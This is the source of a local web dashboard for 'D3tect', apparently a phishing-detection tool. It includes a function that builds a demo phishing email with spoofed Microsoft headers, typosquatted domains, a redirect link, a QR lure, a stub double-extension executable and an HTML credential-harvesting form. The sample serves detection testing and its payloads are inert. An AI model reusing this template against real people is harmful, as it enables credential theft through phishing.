"""Local HTTP server, JSON REST API, and Server-Sent Events (SSE) endpoint for D3tect GUI."""

import base64
import io
import json
import queue
import re
import socket
import webbrowser
import zipfile
from email.message import EmailMessage
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlparse

from .config import (
    ROOT_DIR,
    get_api_keys,
    mask_secret,
    save_api_keys,
    save_imap_settings,
)
from .imap_monitor import ImapMonitor
from .qr import generate_qr_png_bytes
from .scanner import EventBus, ScanManager
from .storage import Storage

WEB_DIR = ROOT_DIR / "web"


def build_demo_eml_bytes() -> bytes:
    """
    Build a comprehensive demo phishing .eml showcasing:
      - Lookalike typosquatted domain (micr0soft-security.org)
      - Display name spoofing & Reply-To mismatch & SPF/DKIM/DMARC failure
      - High-urgency Social-Engineering NLP cues
      - Deceptive anchor text & open-redirect parameter unrolling
      - Inline QR Code ("Quishing") PNG image
      - .zip archive attachment containing a double-extension executable (Invoice_Nov2026.pdf.exe)
      - .html smuggling / credential-harvesting form attachment
    """
    qr_png = generate_qr_png_bytes("https://micr0soft-login.org/mfa")
    qr_b64 = base64.b64encode(qr_png).decode("ascii")

    msg = EmailMessage()
    msg["From"] = '"Account Security Alert <security@microsoft.com>" <alert-dispatch@micr0soft-security.org>'
    msg["Reply-To"] = "recovery-desk@gmail.com"
    msg["Return-Path"] = "<bounce@micr0soft-security.org>"
    msg["To"] = "user@company.local"
    msg["Subject"] = "[Action Required] Immediate action within 24 hours to prevent account suspension"
    msg["Date"] = "Wed, 11 Nov 2026 15:15:00 +0200"
    msg["Message-ID"] = "<demo-phish-v2@d3tect.local>"
    msg["Received"] = (
        "from micr0soft-security.org (unknown [93.184.215.14]) "
        "by mx.company.local with ESMTP id demo12345; Wed, 11 Nov 2026 15:15:00 +0200"
    )
    msg["Authentication-Results"] = (
        "mx.company.local; spf=fail (sender IP is 93.184.215.14) smtp.mailfrom=micr0soft-security.org; "
        "dkim=fail; dmarc=fail action=quarantine header.from=micr0soft-security.org"
    )

    msg.set_content(
        "URGENT SECURITY ALERT: Unusual sign-in activity was detected from 93.184.215.14.\n"
        "Immediate action is required within 24 hours to prevent account suspension.\n"
        "Verify your password immediately at: https://example.com/out?redirect=https://paypa1-verify.org/login\n"
        "Or scan the QR code in this email to re-authenticate your session.\n"
    )

    html_body = f"""<html>
  <body>
    <p><strong>FINAL WARNING — Immediate Action Required Within 24 Hours</strong></p>
    <p>We detected an unusual sign-in attempt on your workspace account from IP <b>93.184.215.14</b>.</p>
    <p>Please verify your password immediately to prevent suspension:</p>
    <p><a href="https://example.com/out?redirect=https://paypa1-verify.org/login">https://login.microsoft.com/security-review</a></p>
    <p>Alternatively, scan the QR code below to verify your identity on mobile:</p>
    <p><img src="data:image/png;base64,{qr_b64}" alt="MFA Security QR Code" /></p>
  </body>
</html>"""
    msg.add_alternative(html_body, subtype="html")

    # 1. Attach in-memory .zip archive hiding a double-extension executable
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("Remittance_Notes.txt", b"Please review the enclosed Q4 overdue invoice.")
        zf.writestr("Invoice_Nov2026.pdf.exe", b"MZ-SIMULATED-DOUBLE-EXT-PAYLOAD-FOR-D3TECT-DEMO")
    msg.add_attachment(
        zip_buf.getvalue(),
        maintype="application",
        subtype="zip",
        filename="Urgent_Invoice_2026.zip",
    )

    # 2. Attach .html smuggling / credential harvesting form lure
    smuggled_html = (
        b"<html><body>"
        b"<h3>Secure Voicemail Portal - Sign in to listen</h3>"
        b"<form action='https://micr0soft-login.org/harvest' method='POST'>"
        b"<input type='email' name='user' /><input type='password' name='pass' />"
        b"</form>"
        b"<script>const raw = atob('TVotU01VR0dMRUQ='); const b = new Blob([new Uint8Array(8)]); const u = URL.createObjectURL(b);</script>"
        b"</body></html>"
    )
    msg.add_attachment(
        smuggled_html,
        maintype="text",
        subtype="html",
        filename="VoiceMail_Player.html",
    )
    return msg.as_bytes()


DEMO_EML_SAMPLE = build_demo_eml_bytes().decode("utf-8", errors="ignore")

SCAN_ID_ROUTE = re.compile(r"^/api/scans/([a-zA-Z0-9_-]+)$")
SCAN_RESCAN_ROUTE = re.compile(r"^/api/scans/([a-zA-Z0-9_-]+)/rescan$")


class AppContext:
    def __init__(self, db_path: Path | None = None):
        self.storage = Storage(db_path=db_path) if db_path else Storage()
        self.events = EventBus()
        self.scanner = ScanManager(self.storage, self.events)
        self.imap = ImapMonitor(self.storage, self.scanner, self.events)

    def build_status_payload(self) -> dict:
        keys = get_api_keys()
        return {
            "keys": {
                svc: {
                    "configured": bool(val),
                    "masked": mask_secret(val),
                }
                for svc, val in keys.items()
            },
            "imap": self.imap.get_status(),
            "stats": self.storage.get_stats(),
        }


class D3tectHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, server_address, RequestHandlerClass, app: AppContext):
        super().__init__(server_address, RequestHandlerClass)
        self.app = app


class D3tectRequestHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    @property
    def app(self) -> AppContext:
        return self.server.app  # type: ignore[attr-defined]

    def log_message(self, format: str, *args) -> None:
        # Keep console clean (suppress noisy static/polling logs)
        return

    def _send_json(self, payload: dict, status: int = 200) -> None:
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        try:
            self.send_response(status)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    def _send_static(self, file_path: Path, content_type: str) -> None:
        if not file_path.exists() or not file_path.is_file():
            self._send_json({"error": "Not found"}, status=404)
            return
        data = file_path.read_bytes()
        try:
            self.send_response(HTTPStatus.OK)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-cache")
            self.end_headers()
            self.wfile.write(data)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    def _read_json_body(self) -> dict:
        length = int(self.headers.get("Content-Length", "0") or "0")
        if length <= 0:
            return {}
        if length > 35 * 1024 * 1024:
            raise ValueError("Request payload exceeds 35 MB limit.")
        raw = self.rfile.read(length)
        return json.loads(raw.decode("utf-8"))

    # -------------------- GET --------------------
    def do_GET(self) -> None:
        parsed = urlparse(self.path)
        path = parsed.path

        if path in ("/", "/index.html"):
            return self._send_static(WEB_DIR / "index.html", "text/html; charset=utf-8")
        if path == "/styles.css":
            return self._send_static(WEB_DIR / "styles.css", "text/css; charset=utf-8")
        if path == "/app.js":
            return self._send_static(WEB_DIR / "app.js", "application/javascript; charset=utf-8")

        if path == "/api/status":
            return self._send_json(self.app.build_status_payload())

        if path == "/api/scans":
            return self._send_json(
                {
                    "scans": self.app.storage.list_scans(limit=250),
                    "stats": self.app.storage.get_stats(),
                }
            )

        m_scan = SCAN_ID_ROUTE.match(path)
        if m_scan:
            scan = self.app.storage.get_scan(m_scan.group(1), include_report=True)
            if not scan:
                return self._send_json({"error": "Scan not found"}, status=404)
            return self._send_json({"scan": scan})

        if path == "/api/events":
            return self._handle_sse()

        self._send_json({"error": f"Unknown route: {path}"}, status=404)

    # -------------------- POST --------------------
    def do_POST(self) -> None:
        path = urlparse(self.path).path
        try:
            body = self._read_json_body()
        except Exception as exc:
            return self._send_json({"ok": False, "error": f"Invalid JSON body: {exc}"}, status=400)

        if path == "/api/scan/eml":
            return self._handle_scan_eml(body)

        if path == "/api/scan/demo":
            scan = self.app.scanner.enqueue_email_bytes(
                build_demo_eml_bytes(),
                source="eml_upload",
                source_ref="demo_phishing_sample.eml",
                force_refresh=False,
            )
            return self._send_json({"ok": True, "scans": [scan]})

        if path == "/api/scan/ioc":
            target = str(body.get("target", "")).strip()
            if not target:
                return self._send_json({"ok": False, "error": "Enter a URL or IP address."}, status=400)
            scan = self.app.scanner.enqueue_quick_ioc(
                target, force_refresh=bool(body.get("force_refresh", True))
            )
            return self._send_json({"ok": True, "scan": scan})

        m_rescan = SCAN_RESCAN_ROUTE.match(path)
        if m_rescan:
            scan = self.app.scanner.rescan(m_rescan.group(1))
            if not scan:
                return self._send_json({"ok": False, "error": "Scan not found"}, status=404)
            return self._send_json({"ok": True, "scan": scan})

        if path == "/api/scans/clear":
            deleted = self.app.storage.clear_scans()
            return self._send_json({"ok": True, "deleted": deleted, "stats": self.app.storage.get_stats()})

        if path == "/api/settings/keys":
            save_api_keys(body)
            return self._send_json({"ok": True, **self.app.build_status_payload()})

        if path == "/api/imap/test":
            if body.get("save_to_env"):
                save_imap_settings(body)
            result = self.app.imap.test_connection(body)
            return self._send_json({**result, "imap": self.app.imap.get_status()})

        if path == "/api/imap/start":
            if body.get("save_to_env"):
                save_imap_settings(body)
            result = self.app.imap.start(body)
            status_code = 200 if result.get("ok") else 400
            return self._send_json(result, status=status_code)

        if path == "/api/imap/stop":
            return self._send_json(self.app.imap.stop())

        if path == "/api/imap/check-now":
            return self._send_json(self.app.imap.check_now())

        if path == "/api/imap/fetch-latest":
            if body.get("save_to_env"):
                save_imap_settings(body)
            count = int(body.get("count", 3) or 3)
            result = self.app.imap.fetch_latest(count=count, cfg_override=body)
            status_code = 200 if result.get("ok") else 400
            return self._send_json(result, status=status_code)

        self._send_json({"ok": False, "error": f"Unknown route: {path}"}, status=404)

    # -------------------- DELETE --------------------
    def do_DELETE(self) -> None:
        path = urlparse(self.path).path
        m_scan = SCAN_ID_ROUTE.match(path)
        if m_scan:
            ok = self.app.storage.delete_scan(m_scan.group(1))
            return self._send_json(
                {"ok": ok, "stats": self.app.storage.get_stats()},
                status=200 if ok else 404,
            )
        self._send_json({"ok": False, "error": "Unknown route"}, status=404)

    # -------------------- Helpers --------------------
    def _handle_scan_eml(self, body: dict) -> None:
        force_refresh = bool(body.get("force_refresh", False))
        created_scans = []

        files = body.get("files")
        if isinstance(files, list) and files:
            for item in files:
                fname = str(item.get("filename", "uploaded.eml")).strip() or "uploaded.eml"
                b64 = item.get("content_base64", "")
                if not b64:
                    continue
                raw_bytes = base64.b64decode(b64)
                created_scans.append(
                    self.app.scanner.enqueue_email_bytes(
                        raw_bytes,
                        source="eml_upload",
                        source_ref=fname,
                        force_refresh=force_refresh,
                    )
                )
        elif body.get("content_base64"):
            fname = str(body.get("filename", "uploaded.eml")).strip() or "uploaded.eml"
            raw_bytes = base64.b64decode(body["content_base64"])
            created_scans.append(
                self.app.scanner.enqueue_email_bytes(
                    raw_bytes,
                    source="eml_upload",
                    source_ref=fname,
                    force_refresh=force_refresh,
                )
            )
        elif body.get("raw_text"):
            raw_text = str(body["raw_text"])
            created_scans.append(
                self.app.scanner.enqueue_email_bytes(
                    raw_text.encode("utf-8", errors="replace"),
                    source="raw_paste",
                    source_ref="Pasted Raw Email",
                    force_refresh=force_refresh,
                )
            )
        else:
            return self._send_json(
                {"ok": False, "error": "Provide at least one .eml file or pasted email source."},
                status=400,
            )

        return self._send_json({"ok": True, "scans": created_scans})

    def _handle_sse(self) -> None:
        sub_q = self.app.events.subscribe()
        try:
            self.send_response(HTTPStatus.OK)
            self.send_header("Content-Type", "text/event-stream; charset=utf-8")
            self.send_header("Cache-Control", "no-cache")
            self.send_header("Connection", "keep-alive")
            self.send_header("X-Accel-Buffering", "no")
            self.end_headers()

            init_msg = f"event: connected\ndata: {json.dumps({'ok': True})}\n\n".encode("utf-8")
            self.wfile.write(init_msg)
            self.wfile.flush()

            while True:
                try:
                    evt = sub_q.get(timeout=12.0)
                    payload = (
                        f"event: {evt['event']}\n"
                        f"data: {json.dumps(evt['data'], ensure_ascii=False)}\n\n"
                    ).encode("utf-8")
                    self.wfile.write(payload)
                    self.wfile.flush()
                except queue.Empty:
                    self.wfile.write(b": keepalive\n\n")
                    self.wfile.flush()
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, OSError):
            pass
        finally:
            self.app.events.unsubscribe(sub_q)


def _find_available_port(host: str, preferred_port: int) -> int:
    for candidate in range(preferred_port, preferred_port + 20):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            try:
                s.bind((host, candidate))
                return candidate
            except OSError:
                continue
    return preferred_port


def run_web_dashboard(host: str = "127.0.0.1", port: int = 8080, open_browser: bool = True) -> None:
    actual_port = _find_available_port(host, port)
    app = AppContext()
    server = D3tectHTTPServer((host, actual_port), D3tectRequestHandler, app)
    url = f"http://{host}:{actual_port}"

    print("=" * 56)
    print("  D3tect — Email Phishing & Live Inbox Security Console")
    print("=" * 56)
    print(f"  Dashboard URL : {url}")
    keys = get_api_keys()
    configured = [k for k, v in keys.items() if v]
    print(f"  Active Intel  : {', '.join(configured) if configured else 'None (configure in Settings)'}")
    print("  Press Ctrl+C to stop the server.")
    print("=" * 56)

    if open_browser:
        try:
            webbrowser.open(url)
        except Exception:
            pass

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[+] Shutting down D3tect server...")
    finally:
        app.imap.stop()
        server.server_close()
        app.storage.close()
